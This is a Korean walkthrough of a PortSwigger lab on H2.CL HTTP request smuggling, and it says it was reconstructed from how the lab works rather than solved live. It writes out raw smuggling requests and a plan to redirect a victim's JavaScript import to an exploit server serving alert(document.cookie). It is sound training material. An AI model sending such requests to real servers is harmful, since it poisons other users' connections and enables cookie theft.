# H2.CL 요청 스머글링

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-cl-request-smuggling)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

H2.CL 스머글링.

## 풀이

H2 다운그레이드 환경에서 `Content-Length: 0`을 이용해 본문을 밀반입(H2.CL)한다. 후속 요청을 공격자 호스트로 리다이렉트시켜, 피해자가 JS 리소스를 불러오는 순간 응답을 바꿔치기한다.

1. 프리픽스 밀반입 확인:

```
POST / HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 0

SMUGGLED
```

2. `GET /resources`가 `/resources/`로 리다이렉트되는 것을 확인한다. 임의 Host로 `/resources` 요청 시작을 밀반입:

```
POST / HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 0

GET /resources HTTP/1.1
Host: foo
Content-Length: 5

x=1
```

후속 요청이 임의 호스트로 리다이렉트됨을 확인한다.

3. 익스플로잇 서버의 파일 경로를 `/resources`로 바꾸고 body에 `alert(document.cookie)`를 넣어 저장한다.
4. Host를 익스플로잇 서버로 지정해 밀반입하고, 피해자가 JS를 import하기 직전에 연결을 오염시킨다(타이밍이 맞을 때까지 반복).

## 포인트

- H2.CL: 프런트엔드가 H2 프레이밍을, 백엔드가 다운그레이드된 `Content-Length`를 신뢰하는 불일치.
- 후속 요청을 공격자 호스트로 리다이렉트 → 피해자의 JS 로드를 가로채 XSS.
